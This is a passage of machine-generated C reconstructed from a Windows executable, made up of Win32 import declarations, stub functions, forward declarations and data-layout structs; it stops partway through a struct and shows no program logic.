#define CreateFileW CreateFileW_of_headers
#define CreateThread CreateThread_of_headers
#define DecodePointer DecodePointer_of_headers
#define DeleteCriticalSection DeleteCriticalSection_of_headers
#define EncodePointer EncodePointer_of_headers
#define EnterCriticalSection EnterCriticalSection_of_headers
#define ExitProcess ExitProcess_of_headers
#define FlushInstructionCache FlushInstructionCache_of_headers
#define FreeEnvironmentStringsW FreeEnvironmentStringsW_of_headers
#define GetACP GetACP_of_headers
#define GetCPInfo GetCPInfo_of_headers
#define GetConsoleCP GetConsoleCP_of_headers
#define GetConsoleMode GetConsoleMode_of_headers
#define GetCurrentProcess GetCurrentProcess_of_headers
#define GetCurrentProcessId GetCurrentProcessId_of_headers
#define GetCurrentThread GetCurrentThread_of_headers
#define GetCurrentThreadId GetCurrentThreadId_of_headers
#define GetEnvironmentStringsW GetEnvironmentStringsW_of_headers
#define GetExitCodeThread GetExitCodeThread_of_headers
#define GetLastError GetLastError_of_headers
#define GetModuleFileNameA GetModuleFileNameA_of_headers
#define GetModuleFileNameW GetModuleFileNameW_of_headers
#define GetModuleHandleW GetModuleHandleW_of_headers
#define GetOEMCP GetOEMCP_of_headers
#define GetProcAddress GetProcAddress_of_headers
#define GetProcessHeap GetProcessHeap_of_headers
#define GetStartupInfoW GetStartupInfoW_of_headers
#define GetStdHandle GetStdHandle_of_headers
#define GetStringTypeW GetStringTypeW_of_headers
#define GetSystemTimeAsFileTime GetSystemTimeAsFileTime_of_headers
#define HeapAlloc HeapAlloc_of_headers
#define HeapFree HeapFree_of_headers
#define HeapReAlloc HeapReAlloc_of_headers
#define HeapSize HeapSize_of_headers
#define InitializeCriticalSectionAndSpinCount InitializeCriticalSectionAndSpinCount_of_headers
#define IsDebuggerPresent IsDebuggerPresent_of_headers
#define IsProcessorFeaturePresent IsProcessorFeaturePresent_of_headers
#define IsValidCodePage IsValidCodePage_of_headers
#define LCMapStringW LCMapStringW_of_headers
#define LeaveCriticalSection LeaveCriticalSection_of_headers
#define LoadLibraryA LoadLibraryA_of_headers
#define MessageBoxA MessageBoxA_of_headers
#define MultiByteToWideChar MultiByteToWideChar_of_headers
#define QueryPerformanceCounter QueryPerformanceCounter_of_headers
#define RaiseException RaiseException_of_headers
#define ResumeThread ResumeThread_of_headers
#define SetFilePointerEx SetFilePointerEx_of_headers
#define SetLastError SetLastError_of_headers
#define SetUnhandledExceptionFilter SetUnhandledExceptionFilter_of_headers
#define Sleep Sleep_of_headers
#define SuspendThread SuspendThread_of_headers
#define TerminateProcess TerminateProcess_of_headers
#define TerminateThread TerminateThread_of_headers
#define TlsAlloc TlsAlloc_of_headers
#define TlsFree TlsFree_of_headers
#define TlsGetValue TlsGetValue_of_headers
#define TlsSetValue TlsSetValue_of_headers
#define UnhandledExceptionFilter UnhandledExceptionFilter_of_headers
#define VirtualAlloc VirtualAlloc_of_headers
#define VirtualFree VirtualFree_of_headers
#define VirtualProtect VirtualProtect_of_headers
#define VirtualQuery VirtualQuery_of_headers
#define WideCharToMultiByte WideCharToMultiByte_of_headers
#define WriteConsoleW WriteConsoleW_of_headers
#define WriteFile WriteFile_of_headers
#include <intrin.h>
#include <stdarg.h>
#include <stdbool.h>
#include <stdint.h>

#undef CreateFileW
#undef CreateThread
#undef DecodePointer
#undef DeleteCriticalSection
#undef EncodePointer
#undef EnterCriticalSection
#undef ExitProcess
#undef FlushInstructionCache
#undef FreeEnvironmentStringsW
#undef GetACP
#undef GetCPInfo
#undef GetConsoleCP
#undef GetConsoleMode
#undef GetCurrentProcess
#undef GetCurrentProcessId
#undef GetCurrentThread
#undef GetCurrentThreadId
#undef GetEnvironmentStringsW
#undef GetExitCodeThread
#undef GetLastError
#undef GetModuleFileNameA
#undef GetModuleFileNameW
#undef GetModuleHandleW
#undef GetOEMCP
#undef GetProcAddress
#undef GetProcessHeap
#undef GetStartupInfoW
#undef GetStdHandle
#undef GetStringTypeW
#undef GetSystemTimeAsFileTime
#undef HeapAlloc
#undef HeapFree
#undef HeapReAlloc
#undef HeapSize
#undef InitializeCriticalSectionAndSpinCount
#undef IsDebuggerPresent
#undef IsProcessorFeaturePresent
#undef IsValidCodePage
#undef LCMapStringW
#undef LeaveCriticalSection
#undef LoadLibraryA
#undef MessageBoxA
#undef MultiByteToWideChar
#undef QueryPerformanceCounter
#undef RaiseException
#undef ResumeThread
#undef SetFilePointerEx
#undef SetLastError
#undef SetUnhandledExceptionFilter
#undef Sleep
#undef SuspendThread
#undef TerminateProcess
#undef TerminateThread
#undef TlsAlloc
#undef TlsFree
#undef TlsGetValue
#undef TlsSetValue
#undef UnhandledExceptionFilter
#undef VirtualAlloc
#undef VirtualFree
#undef VirtualProtect
#undef VirtualQuery
#undef WideCharToMultiByte
#undef WriteConsoleW
#undef WriteFile
typedef uint8_t _BYTE;
typedef uint16_t _WORD;
typedef uint32_t _DWORD;
typedef uint64_t _QWORD;
typedef uint64_t code(); // a function reached through an address: what it takes is not known

static void UNRECOVERED_here(void) { for (;;) __debugbreak(); }
void *_alloca(size_t);
void *memset(void *, int, size_t);
#ifndef CONCAT44
#define CONCAT44(high, low) ((uint64_t)((uint64_t)(high) << 32 | ((uint32_t)(low))))
#endif
#ifndef UNRECOVERED
#define UNRECOVERED() UNRECOVERED_here() // what the program does there is not known: it stops
#endif
#ifndef rep_movsd
#define rep_movsd(to, from, bytes) __movsd((unsigned long *)(to), (const unsigned long *)(from), (bytes) / 4)
#endif

// of other modules: what they take is not known, they are declared as what the calls read of them
__declspec(dllimport) int __stdcall CreateFileW(int, int, int, int, int, int, int);
__declspec(dllimport) int __stdcall CreateThread(int, int, int, int, int, int);
__declspec(dllimport) int __stdcall DecodePointer(int);
__declspec(dllimport) int __stdcall DeleteCriticalSection(int);
__declspec(dllimport) int __stdcall EncodePointer(int);
__declspec(dllimport) int __stdcall EnterCriticalSection(int);
__declspec(dllimport) int __stdcall ExitProcess(int);
__declspec(dllimport) int __stdcall FlushInstructionCache(int, int, int);
__declspec(dllimport) int __stdcall FreeEnvironmentStringsW(int);
__declspec(dllimport) int __stdcall GetACP(void);
__declspec(dllimport) int __stdcall GetCPInfo(int, int);
__declspec(dllimport) int __stdcall GetConsoleCP(void);
__declspec(dllimport) int __stdcall GetConsoleMode(int, int);
__declspec(dllimport) int __stdcall GetCurrentProcess(void);
__declspec(dllimport) int __stdcall GetCurrentProcessId(void);
__declspec(dllimport) int __stdcall GetCurrentThread(void);
__declspec(dllimport) int __stdcall GetCurrentThreadId(void);
__declspec(dllimport) int __stdcall GetEnvironmentStringsW(void);
__declspec(dllimport) int __stdcall GetExitCodeThread(int, int);
__declspec(dllimport) int __stdcall GetLastError(void);
__declspec(dllimport) int __stdcall GetModuleFileNameA(int, int, int);
__declspec(dllimport) int __stdcall GetModuleFileNameW(int, int, int);
__declspec(dllimport) int __stdcall GetModuleHandleW(int);
__declspec(dllimport) int __stdcall GetOEMCP(void);
__declspec(dllimport) int __stdcall GetProcAddress(int, int);
__declspec(dllimport) int __stdcall GetProcessHeap(void);
__declspec(dllimport) int __stdcall GetStartupInfoW(int);
__declspec(dllimport) int __stdcall GetStdHandle(int);
__declspec(dllimport) int __stdcall GetStringTypeW(int, int, int, int);
__declspec(dllimport) int __stdcall GetSystemTimeAsFileTime(int);
__declspec(dllimport) int __stdcall HeapAlloc(int, int, int);
__declspec(dllimport) int __stdcall HeapFree(int, int, int);
__declspec(dllimport) int __stdcall HeapReAlloc(int, int, int, int);
__declspec(dllimport) int __stdcall HeapSize(int, int, int);
__declspec(dllimport) int __stdcall InitializeCriticalSectionAndSpinCount(int, int);
__declspec(dllimport) int __stdcall IsDebuggerPresent(void);
__declspec(dllimport) int __stdcall IsProcessorFeaturePresent(int);
__declspec(dllimport) int __stdcall IsValidCodePage(int);
__declspec(dllimport) int __stdcall LCMapStringW(int, int, int, int, int, int);
__declspec(dllimport) int __stdcall LeaveCriticalSection(int);
__declspec(dllimport) int __stdcall LoadLibraryA(int);
__declspec(dllimport) int __stdcall MessageBoxA(int, int, int, int);
__declspec(dllimport) int __stdcall MultiByteToWideChar(int, int, int, int, int, int);
__declspec(dllimport) int __stdcall QueryPerformanceCounter(int);
__declspec(dllimport) int __stdcall RaiseException(int, int, int, int);
__declspec(dllimport) int __stdcall ResumeThread(int);
__declspec(dllimport) int __stdcall SetFilePointerEx(int, int, int, int, int);
__declspec(dllimport) int __stdcall SetLastError(int);
__declspec(dllimport) int __stdcall SetUnhandledExceptionFilter(int);
__declspec(dllimport) int __stdcall Sleep(int);
__declspec(dllimport) int __stdcall SuspendThread(int);
__declspec(dllimport) int __stdcall TerminateProcess(int, int);
__declspec(dllimport) int __stdcall TerminateThread(int, int);
__declspec(dllimport) int __stdcall TlsAlloc(void);
__declspec(dllimport) int __stdcall TlsFree(int);
__declspec(dllimport) int __stdcall TlsGetValue(int);
__declspec(dllimport) int __stdcall TlsSetValue(int, int);
__declspec(dllimport) int __stdcall UnhandledExceptionFilter(int);
__declspec(dllimport) int __stdcall VirtualAlloc(int, int, int, int);
__declspec(dllimport) int __stdcall VirtualFree(int, int, int);
__declspec(dllimport) int __stdcall VirtualProtect(int, int, int, int);
__declspec(dllimport) int __stdcall VirtualQuery(int, int, int);
__declspec(dllimport) int __stdcall WideCharToMultiByte(int, int, int, int, int, int, int, int);
__declspec(dllimport) int __stdcall WriteConsoleW(int, int, int, int, int);
__declspec(dllimport) int __stdcall WriteFile(int, int, int, int, int);

// called, and not written here: they stop the program
uint64_t sub_401005() { for (;;) __debugbreak(); }
uint64_t sub_40100a() { for (;;) __debugbreak(); }
uint64_t sub_401014() { for (;;) __debugbreak(); }
uint64_t sub_401019() { for (;;) __debugbreak(); }
uint64_t sub_401023() { for (;;) __debugbreak(); }
uint64_t sub_40102d() { for (;;) __debugbreak(); }
uint64_t sub_401032() { for (;;) __debugbreak(); }
uint64_t sub_401037() { for (;;) __debugbreak(); }
uint64_t sub_40104b() { for (;;) __debugbreak(); }
uint64_t sub_401055() { for (;;) __debugbreak(); }
uint64_t sub_401078() { for (;;) __debugbreak(); }
uint64_t sub_401082() { for (;;) __debugbreak(); }
uint64_t sub_401087() { for (;;) __debugbreak(); }
uint64_t sub_401091() { for (;;) __debugbreak(); }
uint64_t sub_40109b() { for (;;) __debugbreak(); }
uint64_t sub_4010b9() { for (;;) __debugbreak(); }
uint64_t sub_4010c8() { for (;;) __debugbreak(); }
uint64_t sub_4010d2() { for (;;) __debugbreak(); }
uint64_t sub_4010e6() { for (;;) __debugbreak(); }
uint64_t sub_4010f0() { for (;;) __debugbreak(); }
uint64_t sub_4010ff() { for (;;) __debugbreak(); }
uint64_t sub_401118() { for (;;) __debugbreak(); }
uint64_t sub_40111d() { for (;;) __debugbreak(); }
uint64_t sub_401122() { for (;;) __debugbreak(); }
uint64_t sub_40112c() { for (;;) __debugbreak(); }
uint64_t sub_401145() { for (;;) __debugbreak(); }
uint64_t sub_40114a() { for (;;) __debugbreak(); }
uint64_t sub_40114f() { for (;;) __debugbreak(); }
uint64_t sub_403660() { for (;;) __debugbreak(); }
uint64_t sub_40f35d() { for (;;) __debugbreak(); }
uint64_t sub_40f371() { for (;;) __debugbreak(); }
uint64_t sub_40f424() { for (;;) __debugbreak(); }
uint64_t sub_4110c0() { for (;;) __debugbreak(); }
uint64_t sub_4113f7() { for (;;) __debugbreak(); }
uint64_t sub_411adf() { for (;;) __debugbreak(); }
uint64_t sub_411bfc() { for (;;) __debugbreak(); }
uint64_t sub_411c08() { for (;;) __debugbreak(); }
uint64_t sub_411d6c() { for (;;) __debugbreak(); }
uint64_t sub_412d50() { for (;;) __debugbreak(); }
uint64_t sub_41333a() { for (;;) __debugbreak(); }
uint64_t sub_413c96() { for (;;) __debugbreak(); }
uint64_t sub_4152ef() { for (;;) __debugbreak(); }
uint64_t sub_41627a() { for (;;) __debugbreak(); }
uint64_t sub_416622() { for (;;) __debugbreak(); }
uint64_t sub_4167ce() { for (;;) __debugbreak(); }
uint64_t sub_416e6c() { for (;;) __debugbreak(); }
uint64_t sub_417359() { for (;;) __debugbreak(); }
uint64_t sub_41736c() { for (;;) __debugbreak(); }
uint64_t sub_41742b() { for (;;) __debugbreak(); }
uint64_t sub_417525() { for (;;) __debugbreak(); }
uint64_t sub_417529() { for (;;) __debugbreak(); }
uint64_t sub_417539() { for (;;) __debugbreak(); }
uint64_t sub_417559() { for (;;) __debugbreak(); }
uint64_t sub_41755d() { for (;;) __debugbreak(); }
uint64_t sub_417833() { for (;;) __debugbreak(); }
uint64_t sub_4179cf() { for (;;) __debugbreak(); }
uint64_t sub_417c62() { for (;;) __debugbreak(); }
uint64_t sub_417ef9() { for (;;) __debugbreak(); }
uint64_t sub_41868c() { for (;;) __debugbreak(); }
uint64_t sub_418796() { for (;;) __debugbreak(); }
uint64_t sub_418843() { for (;;) __debugbreak(); }
uint64_t sub_418879() { for (;;) __debugbreak(); }
uint64_t sub_41890a() { for (;;) __debugbreak(); }
uint64_t sub_4189e5() { for (;;) __debugbreak(); }
uint64_t sub_418ab3() { for (;;) __debugbreak(); }
uint64_t sub_418c97() { for (;;) __debugbreak(); }
uint64_t sub_418eb7() { for (;;) __debugbreak(); }
uint64_t sub_4192b2() { for (;;) __debugbreak(); }
uint64_t sub_4196f2() { for (;;) __debugbreak(); }
uint64_t sub_419cb0() { for (;;) __debugbreak(); }
uint64_t sub_41aa9f() { for (;;) __debugbreak(); }
uint64_t sub_41ab78() { for (;;) __debugbreak(); }
uint64_t sub_41afa8() { for (;;) __debugbreak(); }
uint64_t sub_41b79c() { for (;;) __debugbreak(); }
uint64_t sub_41b86c() { for (;;) __debugbreak(); }
uint64_t sub_41b9a9() { for (;;) __debugbreak(); }
uint64_t sub_41b9f5() { for (;;) __debugbreak(); }
uint64_t sub_41c099() { for (;;) __debugbreak(); }
uint64_t sub_41c0a5() { for (;;) __debugbreak(); }
uint64_t sub_41c145() { for (;;) __debugbreak(); }
uint64_t sub_41c154() { for (;;) __debugbreak(); }
uint64_t sub_41c3a6() { for (;;) __debugbreak(); }
uint64_t sub_41c3b5() { for (;;) __debugbreak(); }
uint64_t sub_41c3e8() { for (;;) __debugbreak(); }
uint64_t sub_41ccb8() { for (;;) __debugbreak(); }
uint64_t sub_41cdb0() { for (;;) __debugbreak(); }
uint64_t sub_4222d4() { for (;;) __debugbreak(); }
uint64_t sub_424690() { for (;;) __debugbreak(); }
uint64_t sub_4246b1() { for (;;) __debugbreak(); }
uint64_t sub_424fd3() { for (;;) __debugbreak(); }
uint64_t sub_424fe4() { for (;;) __debugbreak(); }
uint64_t sub_425064() { for (;;) __debugbreak(); }
uint64_t sub_42507c() { for (;;) __debugbreak(); }
uint64_t sub_4250be() { for (;;) __debugbreak(); }
uint64_t sub_4250cf() { for (;;) __debugbreak(); }
uint64_t sub_425143() { for (;;) __debugbreak(); }
uint64_t sub_428266() { for (;;) __debugbreak(); }
uint64_t sub_428b6e() { for (;;) __debugbreak(); }
uint64_t sub_428b8a() { for (;;) __debugbreak(); }
uint64_t sub_4294f0() { for (;;) __debugbreak(); }
uint64_t sub_4295f1() { for (;;) __debugbreak(); }
uint64_t sub_4295f7() { for (;;) __debugbreak(); }
uint64_t sub_4298e0() { for (;;) __debugbreak(); }
uint64_t sub_42a0a0() { for (;;) __debugbreak(); }
uint64_t sub_42a5c0() { for (;;) __debugbreak(); }
uint64_t sub_42a7a0() { for (;;) __debugbreak(); }
uint64_t sub_42a800() { for (;;) __debugbreak(); }
uint64_t sub_42a920() { for (;;) __debugbreak(); }
uint64_t sub_42a940() { for (;;) __debugbreak(); }
uint64_t sub_42a9a0() { for (;;) __debugbreak(); }
uint64_t sub_42a9d0() { for (;;) __debugbreak(); }
uint64_t sub_42aa00() { for (;;) __debugbreak(); }
uint64_t sub_42aa70() { for (;;) __debugbreak(); }
uint64_t sub_42aae0() { for (;;) __debugbreak(); }
uint64_t sub_42ae30() { for (;;) __debugbreak(); }
uint64_t sub_42b218() { for (;;) __debugbreak(); }
uint64_t sub_42b259() { for (;;) __debugbreak(); }
uint64_t sub_42b2b5() { for (;;) __debugbreak(); }
uint64_t sub_42b3c3() { for (;;) __debugbreak(); }
uint64_t sub_42b456() { for (;;) __debugbreak(); }
uint64_t sub_42b47b() { for (;;) __debugbreak(); }
uint64_t sub_42b4a0() { for (;;) __debugbreak(); }
uint64_t sub_42b4c5() { for (;;) __debugbreak(); }
uint64_t sub_42b544() { for (;;) __debugbreak(); }
uint64_t sub_42b60f() { for (;;) __debugbreak(); }
uint64_t sub_42b7f1() { for (;;) __debugbreak(); }
uint64_t sub_42b8fb() { for (;;) __debugbreak(); }
uint64_t sub_42b96f() { for (;;) __debugbreak(); }
uint64_t sub_42b9e0() { for (;;) __debugbreak(); }
uint64_t sub_42ba33() { for (;;) __debugbreak(); }
uint64_t sub_4316ce() { for (;;) __debugbreak(); }
uint64_t sub_43176f() { for (;;) __debugbreak(); }
uint64_t asm_mov() { for (;;) __debugbreak(); }
uint64_t asm_pushfd() { for (;;) __debugbreak(); }

int __cdecl sub_40103c();
int __cdecl sub_40107d();
int __cdecl sub_4010f5();
int __cdecl sub_401109();
int __cdecl sub_401113();
int __fastcall sub_401127();
int __cdecl sub_403640();
int __cdecl sub_403650();
int __cdecl sub_403670();
int __cdecl sub_403680();
int __cdecl sub_403690();
int __cdecl sub_4036a0();
int __cdecl sub_407fb0();
int __cdecl sub_408df0();
int __cdecl sub_408e00();
int __cdecl sub_408e10();
int __cdecl sub_40e5a0();
void __cdecl sub_40e65e();
int __cdecl sub_40e696();
void __cdecl sub_40e8e4();
void __cdecl sub_40e900();
int __cdecl sub_40efb1();
__int64 __cdecl sub_40f1b0(unsigned int a1, unsigned __int8 a2, unsigned int a3);
int __cdecl sub_40f556();
int __cdecl sub_40f71b();
int __cdecl sub_40f7a9();
int __fastcall sub_40fd7d();
int __cdecl sub_411355();
int __cdecl sub_41138d();
int __cdecl sub_4113c3();
int __cdecl sub_4113e5();
int __cdecl sub_4113ee();
int __cdecl sub_411c4a();
int __cdecl sub_411c62();
int __cdecl sub_411cd1();
int __cdecl sub_411d72();
int __cdecl sub_411d7b();
int __cdecl sub_411d84();
int __cdecl sub_4120c2();
int __fastcall sub_41212a();
int __cdecl sub_4121dd();
int __cdecl sub_412359();
int __cdecl sub_41243a();
int __cdecl sub_412487();
void __cdecl sub_412523();
int __cdecl sub_412563();
int __cdecl sub_41272b();
int __cdecl sub_412768();
int __cdecl sub_412787();
int __cdecl sub_412837();
int __cdecl sub_412872();
int __cdecl sub_412bef();
int __cdecl sub_412c50();
void __cdecl sub_412cb0();
void __cdecl sub_412cf5();
int __cdecl sub_412eec();
int __cdecl sub_412f94();
int __cdecl sub_413034();
int __cdecl sub_41303d();
int __cdecl sub_413076();
int __cdecl sub_415f77();
int __cdecl sub_4162d1();
int __cdecl sub_416329();
int __cdecl sub_4163f6();
int __cdecl sub_416588();
int __cdecl sub_416625();
int __cdecl sub_41665f();
int __cdecl sub_4167d1();
int __cdecl sub_416807();
int __cdecl sub_416cb0();
int __cdecl sub_417059();
int __cdecl sub_4170a1();
int __cdecl sub_417255();
__int64 __cdecl sub_417280();
int __cdecl sub_4172d0();
int __cdecl sub_417390();
int __cdecl sub_4173f0();
int __cdecl sub_41742e();
int __cdecl sub_417434();
int __cdecl sub_4174ec();
int __cdecl sub_417580();
int __cdecl sub_41776a();
int __cdecl sub_417796();
int __cdecl sub_417ca3();
int __cdecl sub_4180fd();
int __cdecl sub_4182d2(int a1, unsigned __int8 a2, unsigned int a3, unsigned __int8 a4);
int __cdecl sub_4184ec();
int __cdecl sub_4185a6();
int __cdecl sub_41a545();
int __cdecl sub_41a78e();
void __cdecl sub_41a7d4();
int __cdecl sub_41a7f2();
int __cdecl sub_41a8ea();
int __cdecl sub_41afb1();
int __cdecl sub_41b4cf();
int __cdecl sub_41cbc0();
int __cdecl sub_4222fe();
int __cdecl sub_425185();
int __cdecl sub_426fa7();
int __cdecl sub_428d30();
int __cdecl sub_428ed0();
int __cdecl sub_428f30();
int __cdecl sub_429210();
int __cdecl sub_429450();
__int64 __cdecl sub_429480();
int __cdecl sub_4296c0();
int __cdecl sub_429720();
int __cdecl sub_429880();
int __stdcall sub_4298c0();
int __stdcall sub_429ce0();
int __cdecl sub_42a020();
int __cdecl sub_42a090();
int __stdcall sub_42a500();
int __fastcall sub_42abc0();
int __fastcall sub_42ac50();
int __stdcall sub_42af50();
int __cdecl sub_42b264();
void __cdecl sub_42b2da();
int __cdecl sub_40101e();
int __cdecl sub_401028();
int __cdecl sub_40105a();
int __cdecl sub_401069();
int __cdecl sub_401073();
int __cdecl sub_40108c();
int __cdecl sub_401096();
int __cdecl sub_4010af(int a1, int a2, unsigned __int16 a3, int a4, int a5);
void __cdecl sub_4010cd();
int __cdecl sub_4010d7();
int __cdecl sub_4010dc();
int __cdecl sub_4010eb();
int __cdecl sub_4010fa();
int __cdecl sub_401104();
int __cdecl sub_401140();
int __cdecl sub_40dc70();
int __cdecl sub_40e795();
int __cdecl sub_40f043();
int __cdecl sub_40f07e();
int __cdecl sub_40f0d1();
void __cdecl sub_40f3e0();
int __cdecl sub_40f563();
int __cdecl sub_40f58e();
int __cdecl sub_40f5b9();
int __cdecl sub_40f609();
int __cdecl sub_40f61c();
int __cdecl sub_40f63d();
int __cdecl sub_40f696();
int __cdecl sub_40f783();
int __cdecl sub_40f7b6();
int __cdecl sub_40fab6();
int __cdecl sub_40fb9e();
int __cdecl sub_410ab6();
void __cdecl sub_4110f4();
void __cdecl sub_411217();
int __cdecl sub_411242();
int __cdecl sub_4112d5();
void __cdecl sub_411511();
int __cdecl sub_411526();
int __cdecl sub_41153a();
int __cdecl sub_411573();
int __cdecl sub_411597();
int __cdecl sub_411754();
int __cdecl sub_411794();
int __cdecl sub_4117f0();
void __cdecl sub_411dfa();
int __cdecl sub_412447();
int __cdecl sub_412749();
int __fastcall sub_4128a0();
int __cdecl sub_412bfd();
int __cdecl sub_412c0b();
int __cdecl sub_412c20();
void __cdecl sub_412ee4();
int __cdecl sub_413125();
int __cdecl sub_413201();
int __cdecl sub_413225();
int __cdecl sub_413279();
int __cdecl sub_413340();
int __cdecl sub_413368();
__int64 __cdecl sub_413bcd();
int __cdecl sub_413c9f();
__int64 __cdecl sub_413cc9();
int __cdecl sub_413d3c();
void __cdecl sub_41600c();
int __cdecl sub_416166();
int __cdecl sub_416206();
int __cdecl sub_41627d();
int __cdecl sub_416286();
int __cdecl sub_4162ef();
__int64 __cdecl sub_416397();
int __cdecl sub_416a3a(unsigned __int8 a1, int a2);
int __cdecl sub_416ba1();
int __cdecl sub_4170e8();
int __cdecl sub_417e8d();
__int64 __cdecl sub_418180();
int __cdecl sub_418888();
int __cdecl sub_41890d();
int __cdecl sub_418b45();
int __cdecl sub_418d44();
int __cdecl sub_418d6a();
int __cdecl sub_418e5f();
int __cdecl sub_418ec3();
void __cdecl sub_4191b6();
void __cdecl sub_41968b();
void __cdecl sub_419930();
int __cdecl sub_41b23b();
int __cdecl sub_41b351();
int __cdecl sub_41b51b();
void __cdecl sub_41b6a5();
__int64 __cdecl sub_41b6c4();
int __cdecl sub_41b8aa();
__int64 __cdecl sub_427fbb();
__int64 __cdecl sub_4288a9();
int __cdecl sub_428b3f();
int __cdecl sub_428c90();
void __cdecl sub_428ce0(int a1, unsigned __int8 a2);
int __cdecl sub_428e00();
int __cdecl sub_428f00();
int __cdecl sub_4293a0();
int __cdecl sub_4293e0();
int __cdecl sub_4294c0();
int __cdecl sub_429630();
int __stdcall sub_429d00();
int __cdecl sub_429f10();
int __fastcall sub_42b3a8();
int __stdcall sub_42b551();

// variables of the program, as they are when it starts: their name says where they are
#pragma pack(push, 1)
struct data_43f2b8 { // next to each other, as in the program
  unsigned __int8 byte_43f2b8[168]; // its end is not proven
  unsigned __int8 byte_43f360[904];
  unsigned __int8 byte_43f6e8[16];
  unsigned __int8 byte_43f6f8[8]; // its end is not proven
};
#define byte_43f2b8 data_43f2b8.byte_43f2b8
#define byte_43f360 data_43f2b8.byte_43f360
#define byte_43f6e8 data_43f2b8.byte_43f6e8
#define byte_43f6f8 data_43f2b8.byte_43f6f8
struct data_43f8a0 { // next to each other, as in the program
  unsigned __int8 byte_43f8a0[16]; // its end is not proven
  unsigned __int8 byte_43f8b0[20];
  unsigned __int8 byte_43f8c4[28]; // its end is not proven
  unsigned __int8 byte_43f8e0[16]; // its end is not proven
  unsigned __int8 byte_43f8f0[20];
  unsigned __int8 byte_43f904[20];
  unsigned __int8 byte_43f918[28];
  unsigned __int8 byte_43f934[152];
  unsigned __int8 byte_43f9cc[4100]; // its end is not proven
  unsigned __int8 byte_4409d0[1024];
  int dword_440dd0[256];
  int dword_4411d0[256];
  int dword_4415d0[256];
  int dword_4419d0[256];
  unsigned __int8 byte_441dd0[1024];
  unsigned __int8 unnamed_4421d0[4];
  unsigned __int8 byte_4421d4[28]; // its end is not proven
  unsigned __int8 unnamed_4421f0[8];
};
#define byte_43f8a0 data_43f8a0.byte_43f8a0
#define byte_43f8b0 data_43f8a0.byte_43f8b0
#define byte_43f8c4 data_43f8a0.byte_43f8c4
#define byte_43f8e0 data_43f8a0.byte_43f8e0
#define byte_43f8f0 data_43f8a0.byte_43f8f0
#define byte_43f904 data_43f8a0.byte_43f904
#define byte_43f918 data_43f8a0.byte_43f918
#define byte_43f934 data_43f8a0.byte_43f934
#define byte_43f9cc data_43f8a0.byte_43f9cc
#define byte_4409d0 data_43f8a0.byte_4409d0
#define dword_440dd0 data_43f8a0.dword_440dd0
#define dword_4411d0 data_43f8a0.dword_4411d0
#define dword_4415d0 data_43f8a0.dword_4415d0
#define dword_4419d0 data_43f8a0.dword_4419d0
#define byte_441dd0 data_43f8a0.byte_441dd0
#define byte_4421d4 data_43f8a0.byte_4421d4
#define unk_4421ec (*(_BYTE *)((char *)&data_43f8a0 + 10572))
#define unk_4421f0 (*(_BYTE *)((char *)&data_43f8a0 + 10576))
#define unk_4421f8 (*(_BYTE *)((char *)&data_43f8a0 + 10584))
struct data_442a1c { // next to each other, as in the program
  unsigned __int8 byte_442a1c[112];
  void *off_442a8c[2]; // its end is not proven
  unsigned __int8 more_442a94[44];
  int dword_442ac0[45];
  void *unnamed_442b74[1];
  unsigned __int8 byte_442b78[96];
  unsigned __int8 byte_442bd8[88]; // its end is not proven
  unsigned __int8 byte_442c30[88];
  unsigned __int8 byte_442c88[72]; // its end is not proven
  unsigned __int8 byte_442cd0[88];
  unsigned __int8 byte_442d28[96];
  unsigned __int8 byte_442d88[72]; // its end is not proven
  unsigned __int8 byte_442dd0[88];
  unsigned __int8 byte_442e28[112];
  unsigned __int8 byte_442e98[80];
  unsigned __int8 byte_442ee8[112];
  unsigned __int8 byte_442f58[112];
  unsigned __int8 byte_442fc8[76];
  unsigned __int8 byte_443014[68];
  unsigned __int8 byte_443058[200]; // its end is not proven
  unsigned __int8 byte_443120[104];
  unsigned __int8 byte_443188[496];
  unsigned __int8 byte_443378[104]; // its end is not proven
  unsigned __int8 byte_4433e0[32]; // its end is not proven
  unsigned __int8 byte_443400[28];
  unsigned __int8 byte_44341c[28];
  unsigned __int8 byte_443438[8]; // its end is not proven
  unsigned __int8 byte_443440[32]; // its end is not proven
  unsigned __int8 byte_443460[52];
  unsigned __int8 byte_443494[48];
  unsigned __int8 byte_4434c4[8];
  unsigned __int8 byte_4434cc[92];
  unsigned __int8 byte_443528[160];
  unsigned __int8 byte_4435c8[736];
  unsigned __int8 byte_4438a8[100];
  void *more_44390c[4];
  unsigned __int8 byte_44391c[12];
  unsigned __int8 byte_443928[12];
  unsigned __int8 byte_443934[12]; // its end is not proven
  unsigned __int8 byte_443940[16]; // its end is not proven
};
extern struct data_442a1c data_442a1c;
#define byte_442a1c data_442a1c.byte_442a1c
#define off_442a8c data_442a1c.off_442a8c
#define dword_442ac0 data_442a1c.dword_442ac0
#define byte_442b78 data_442a1c.byte_442b78
#define byte_442bd8 data_442a1c.byte_442bd8
#define byte_442c30 data_442a1c.byte_442c30
#define byte_442c88 data_442a1c.byte_442c88
#define byte_442cd0 data_442a1c.byte_442cd0
#define byte_442d28 data_442a1c.byte_442d28
#define byte_442d88 data_442a1c.byte_442d88
#define byte_442dd0 data_442a1c.byte_442dd0
#define byte_442e28 data_442a1c.byte_442e28
#define byte_442e98 data_442a1c.byte_442e98
#define byte_442ee8 data_442a1c.byte_442ee8
#define byte_442f58 data_442a1c.byte_442f58
#define byte_442fc8 data_442a1c.byte_442fc8
#define byte_443014 data_442a1c.byte_443014
#define byte_443058 data_442a1c.byte_443058
#define byte_443120 data_442a1c.byte_443120
#define byte_443188 data_442a1c.byte_443188
#define byte_443378 data_442a1c.byte_443378
#define byte_4433e0 data_442a1c.byte_4433e0
#define byte_443400 data_442a1c.byte_443400
#define byte_44341c data_442a1c.byte_44341c
#define byte_443438 data_442a1c.byte_443438
#define byte_443440 data_442a1c.byte_443440
#define byte_443460 data_442a1c.byte_443460
#define byte_443494 data_442a1c.byte_443494
#define byte_4434c4 data_442a1c.byte_4434c4
#define byte_4434cc data_442a1c.byte_4434cc
#define byte_443528 data_442a1c.byte_443528
#define byte_4435c8 data_442a1c.byte_4435c8
#define byte_4438a8 data_442a1c.byte_4438a8
#define byte_44391c data_442a1c.byte_44391c
#define byte_443928 data_442a1c.byte_443928
#define byte_443934 data_442a1c.byte_443934
#define byte_443940 data_442a1c.byte_443940
#define unk_442ac4 (*(void * (*)[45])((char *)&data_442a1c + 168))
struct data_443a78 { // next to each other, as in the program
  unsigned __int8 byte_443a78[8]; // its end is not proven
  unsigned __int8 byte_443a80[8];
  unsigned __int8 byte_443a88[8]; // its end is not proven
  unsigned __int8 byte_443a90[8];
